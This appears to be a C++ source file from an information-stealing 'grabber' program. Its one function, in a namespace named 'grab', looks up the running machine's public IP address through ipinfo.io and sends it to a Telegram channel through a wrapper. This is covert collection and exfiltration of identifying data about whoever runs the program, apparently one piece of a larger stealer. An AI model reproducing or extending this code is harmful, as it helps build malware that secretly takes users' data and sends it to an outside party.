#include "../wrappers/curlwrapper.h"
#include "../debug.h"
#include "../wrappers/telegramwrapper.h"
#include "../utils.h"

#include <matjson.hpp>

namespace grab {
	void GetIpAddress() {
		auto result = matjson::parse(Curl::Get("https://ipinfo.io/json"));
		if (result.isOk()) {
			matjson::Value json = result.unwrap();

			std::string ip = json["ip"].asString().unwrap();
			
			std::string res = Telegram::SendMessageT(utils::escText(ip));
		}
		else {
			Debug::Log("Parse failed: {}");
		}
	}
}